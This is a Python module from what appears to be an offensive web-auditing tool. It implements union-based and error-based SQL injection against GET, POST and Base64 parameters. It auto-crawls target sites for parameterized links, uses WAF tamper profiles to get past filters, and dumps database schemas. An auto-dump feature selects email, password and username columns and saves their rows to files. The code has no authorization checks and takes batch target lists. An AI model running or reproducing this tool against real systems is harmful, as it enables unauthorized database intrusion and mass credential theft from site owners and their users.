"""OOP SQL Injection scanning and extraction modules (Union, Error, POST, Base64)."""

import base64
import difflib
import re
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import parse_qsl, urlencode, urljoin, urlparse, urlunparse

from xnoname.core.base import BaseModule, Finding, ScanResult, Severity
from xnoname.core.payloads import MARKER_HEX, MARKER_TEXT, PayloadRegistry, TamperProfile
from xnoname.core.smart import normalize_url


class ParameterSplitter:
    """Splits multi-parameter URLs so each parameter can be tested independently."""

    @staticmethod
    def split_get_params(url: str) -> List[str]:
        parsed = urlparse(url)
        pairs = parse_qsl(parsed.query, keep_blank_values=True)
        if len(pairs) <= 1:
            return [url]

        targets: List[str] = []
        for idx in range(len(pairs)):
            reordered = [p for i, p in enumerate(pairs) if i != idx] + [pairs[idx]]
            new_query = urlencode(reordered)
            targets.append(urlunparse(parsed._replace(query=new_query)))
        return targets


class UnionSQLiScanner:
    """Reusable Union-based SQLi scanner with WAF tamper fallback."""

    def __init__(self, module: "SQLiModule") -> None:
        self.m = module

    def _send(
        self,
        url: str,
        suffix: str,
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
    ):
        if method.upper() == "POST" and post_data is not None and post_param:
            payload_data = dict(post_data)
            val = payload_data.get(post_param, "") + suffix
            if encode_b64:
                val = base64.b64encode(val.encode()).decode()
            payload_data[post_param] = val
            return self.m.http.post(url, data=payload_data)

        if encode_b64 and "=" in url:
            prefix, raw_val = url.rsplit("=", 1)
            encoded = base64.b64encode((raw_val + suffix).encode()).decode()
            return self.m.http.get(f"{prefix}={encoded}")

        return self.m.http.get(f"{url}{suffix}")

    def check_vulnerability(
        self,
        url: str,
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
    ) -> Tuple[bool, Optional[str]]:
        base_resp = self._send(url, "", method, post_data, post_param, encode_b64)
        if base_resp.error:
            return False, f"Connection error: {base_resp.error}"

        quote_resp = self._send(url, "'", method, post_data, post_param, encode_b64)
        err = PayloadRegistry.detect_sql_error(quote_resp.text)
        if err:
            return True, f"SQL error signature matched: {err}"

        ratio = difflib.SequenceMatcher(None, base_resp.text, quote_resp.text).ratio()
        if ratio < 0.95:
            return True, f"Response diff anomaly (similarity={ratio:.2f})"

        return False, None

    def find_column_count(
        self,
        url: str,
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
    ) -> Optional[int]:
        base_resp = self._send(url, "+order+by+1--+", method, post_data, post_param, encode_b64)
        if base_resp.error or PayloadRegistry.detect_sql_error(base_resp.text):
            return None

        for col in range(self.m.config.order_start, self.m.config.max_columns + 1):
            resp = self._send(url, f"+order+by+{col}--+", method, post_data, post_param, encode_b64)
            if PayloadRegistry.detect_sql_error(resp.text) or (
                difflib.SequenceMatcher(None, base_resp.text, resp.text).ratio() < 0.85
            ):
                return col - 1 if col > 1 else None
        return None

    def find_injectable_columns(
        self,
        url: str,
        col_count: int,
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
    ) -> Tuple[Optional[TamperProfile], List[int]]:
        cols = [f"concat({MARKER_HEX},{i})" for i in range(1, col_count + 1)]
        col_expr = ",".join(cols)

        for profile in PayloadRegistry.get_tamper_profiles():
            suffix = f"{profile.union_prefix}{col_expr}--+"
            resp = self._send(url, suffix, method, post_data, post_param, encode_b64)
            if resp.error:
                continue
            matches = re.findall(rf"{MARKER_TEXT}(\d+)", resp.text)
            if matches:
                return profile, sorted({int(m) for m in matches})
        return None, []

    def extract_dios(
        self,
        url: str,
        col_count: int,
        inject_col: int,
        profile: TamperProfile,
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
    ) -> List[str]:
        for template in PayloadRegistry.DIOS_TEMPLATES:
            cols = [
                template if i == inject_col else str(i)
                for i in range(1, col_count + 1)
            ]
            suffix = f"{profile.union_prefix}{','.join(cols)}--+"
            resp = self._send(url, suffix, method, post_data, post_param, encode_b64)
            if resp.error:
                continue
            items = re.findall(r"<li>([^<]+::[^<]+)", resp.text, re.IGNORECASE)
            if items:
                return list(dict.fromkeys(items))
        return []

    def dump_table_columns(
        self,
        url: str,
        col_count: int,
        inject_col: int,
        profile: TamperProfile,
        table: str,
        columns: List[str],
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
    ) -> List[str]:
        """Dump rows for specific columns from a table using UNION SELECT."""
        col_expr = ",0x3a,".join(columns)
        for template in PayloadRegistry.DUMP_TEMPLATES:
            expr = template.format(table=table, columns=col_expr)
            cols = [expr if i == inject_col else str(i) for i in range(1, col_count + 1)]
            suffix = f"{profile.union_prefix}{','.join(cols)}--+"
            resp = self._send(url, suffix, method, post_data, post_param, encode_b64)
            if resp.error:
                continue
            rows = re.findall(r"<li>([^<]+)", resp.text, re.IGNORECASE)
            if rows:
                return list(dict.fromkeys(r.strip() for r in rows if r.strip()))
        return []


class ErrorSQLiScanner:
    """Reusable Error-Based SQLi scanner (extractvalue / updatexml / rand)."""

    def __init__(self, module: "SQLiModule") -> None:
        self.m = module

    def scan(self, url: str) -> List[Finding]:
        findings: List[Finding] = []
        expressions = {
            "version": "version()",
            "database": "database()",
            "user": "user()",
        }
        for label, expr in expressions.items():
            for tmpl in PayloadRegistry.ERROR_BASED_PAYLOADS:
                payload = tmpl.format(expr=expr)
                resp = self.m.http.get(f"{url}{payload}")
                if resp.error:
                    continue
                match = re.search(r"~([^~]{1,120})~", resp.text)
                if match:
                    findings.append(
                        Finding(
                            category="sqli_error_based",
                            target=url,
                            detail=f"{label}: {match.group(1)}",
                            severity=Severity.HIGH,
                            payload=payload,
                        )
                    )
                    break
        return findings


class SQLiModule(BaseModule):
    """Unified SQL Injection module supporting GET, POST, Base64, Union, and Error modes."""

    name = "sqli"
    description = "Union & Error-based SQLi auditing (GET/POST/Base64/Batch)"

    def __init__(self, config, http_client, reporter, ui) -> None:
        super().__init__(config, http_client, reporter, ui)
        self.union_scanner = UnionSQLiScanner(self)
        self.error_scanner = ErrorSQLiScanner(self)

    def _discover_param_urls(self, base_url: str, max_links: int = 20) -> List[str]:
        """Auto-discover parameterized links when a base URL without query params is provided."""
        resp = self.http.get(base_url)
        if resp.error or not resp.text:
            return []
        base_host = urlparse(base_url).netloc
        found: List[str] = []
        seen = set()
        for raw_href in re.findall(r'href=["\']([^"\'#]+)["\']', resp.text, re.IGNORECASE):
            full = urljoin(base_url, raw_href.strip())
            parsed = urlparse(full)
            if parsed.scheme in ("http", "https") and parsed.netloc == base_host and parsed.query and full not in seen:
                seen.add(full)
                found.append(full)
                if len(found) >= max_links:
                    break
        return found

    def run(
        self,
        target: str = "",
        targets: Optional[List[str]] = None,
        mode: str = "union",
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
        dump_table: Optional[str] = None,
        dump_columns: Optional[List[str]] = None,
        auto_dump: bool = False,
        **kwargs: Any,
    ) -> ScanResult:
        raw_list = [item.strip() for item in (targets if targets else ([target] if target.strip() else [])) if item.strip()]
        target_list = [normalize_url(item) for item in raw_list]
        agg_result = ScanResult(
            module_name=f"sqli_{mode}",
            target=(target_list[0] if target_list else target.strip()) or "none",
        )
        if not target_list:
            agg_result.errors.append("Target URL or URL list file is required.")
            self.reporter.save_scan_result(agg_result)
            return agg_result

        for raw_orig, raw_url in zip(raw_list, target_list):
            if method.upper() == "GET" and not encode_b64 and "?" not in raw_url:
                self.ui.info(f"No query parameters in {raw_url}; auto-crawling for parameterized links...")
                discovered = self._discover_param_urls(raw_url)
                if not discovered and not raw_orig.startswith(("http://", "https://")):
                    https_url = normalize_url(raw_orig, default_scheme="https")
                    discovered = self._discover_param_urls(https_url)
                    if discovered:
                        raw_url = https_url
                if not discovered:
                    agg_result.errors.append(f"{raw_url}: No parameterized links found to test.")
                    continue
                expanded: List[str] = []
                for link in discovered:
                    expanded.extend(ParameterSplitter.split_get_params(link))
            else:
                expanded = (
                    ParameterSplitter.split_get_params(raw_url)
                    if method.upper() == "GET" and not encode_b64
                    else [raw_url]
                )
            for url in expanded:
                self.ui.info(f"Testing [{mode.upper()}] {url}")
                if mode == "error":
                    findings = self.error_scanner.scan(url)
                    for f in findings:
                        agg_result.add_finding(f)
                    continue

                is_vuln, reason = self.union_scanner.check_vulnerability(
                    url, method, post_data, post_param, encode_b64
                )
                if not is_vuln:
                    if reason:
                        agg_result.errors.append(f"{url}: {reason}")
                    if mode == "auto" and method.upper() == "GET" and not encode_b64:
                        for f in self.error_scanner.scan(url):
                            agg_result.add_finding(f)
                    continue

                agg_result.add_finding(
                    Finding(
                        category="sqli_candidate",
                        target=url,
                        detail=reason or "SQLi behavior detected",
                        severity=Severity.MEDIUM,
                    )
                )

                cols = self.union_scanner.find_column_count(
                    url, method, post_data, post_param, encode_b64
                )
                if not cols:
                    self.ui.warning(f"Could not determine column count for {url}")
                    if mode == "auto" and method.upper() == "GET" and not encode_b64:
                        for f in self.error_scanner.scan(url):
                            agg_result.add_finding(f)
                    continue

                profile, inj_cols = self.union_scanner.find_injectable_columns(
                    url, cols, method, post_data, post_param, encode_b64
                )
                if not profile or not inj_cols:
                    self.ui.warning(f"Columns={cols}, but no reflected UNION column found.")
                    if mode == "auto" and method.upper() == "GET" and not encode_b64:
                        for f in self.error_scanner.scan(url):
                            agg_result.add_finding(f)
                    continue

                agg_result.add_finding(
                    Finding(
                        category="sqli_union",
                        target=url,
                        detail=f"Columns={cols}, Injectable={inj_cols}, Tamper={profile.name}",
                        severity=Severity.HIGH,
                        payload=profile.union_prefix,
                    )
                )

                dios_items = self.union_scanner.extract_dios(
                    url, cols, inj_cols[0], profile, method, post_data, post_param, encode_b64
                )
                if dios_items:
                    host = self.reporter.extract_host(url)
                    self.reporter.save_lines("schema_dump.txt", dios_items, host=host)
                    agg_result.add_finding(
                        Finding(
                            category="sqli_schema_dump",
                            target=url,
                            detail=f"Extracted {len(dios_items)} table::column entries",
                            severity=Severity.CRITICAL,
                        )
                    )
                    if auto_dump:
                        grouped: Dict[str, List[str]] = {}
                        for entry in dios_items:
                            if "::" not in entry:
                                continue
                            tbl, col = entry.split("::", 1)
                            if re.search(r"(email|mail|pass|pssw|pwd|user)", col, re.IGNORECASE):
                                grouped.setdefault(tbl, []).append(col)
                        for tbl, tbl_cols in grouped.items():
                            rows = self.union_scanner.dump_table_columns(
                                url, cols, inj_cols[0], profile, tbl, tbl_cols[:4],
                                method, post_data, post_param, encode_b64,
                            )
                            if rows:
                                safe_tbl = self.reporter._safe_filename(tbl, fallback="table")
                                self.reporter.save_lines(f"dump_{safe_tbl}.txt", rows, host=host)
                                agg_result.add_finding(
                                    Finding(
                                        category="sqli_data_dump",
                                        target=url,
                                        detail=f"Auto-dumped {len(rows)} row(s) from {tbl} ({','.join(tbl_cols[:4])})",
                                        severity=Severity.CRITICAL,
                                    )
                                )

                if dump_table and dump_columns:
                    rows = self.union_scanner.dump_table_columns(
                        url, cols, inj_cols[0], profile, dump_table, dump_columns,
                        method, post_data, post_param, encode_b64,
                    )
                    if rows:
                        host = self.reporter.extract_host(url)
                        safe_tbl = self.reporter._safe_filename(dump_table, fallback="table")
                        self.reporter.save_lines(f"dump_{safe_tbl}.txt", rows, host=host)
                        agg_result.add_finding(
                            Finding(
                                category="sqli_data_dump",
                                target=url,
                                detail=f"Dumped {len(rows)} row(s) from {dump_table}",
                                severity=Severity.CRITICAL,
                            )
                        )

        if target_list:
            self.reporter.save_scan_result(agg_result)
        return agg_result
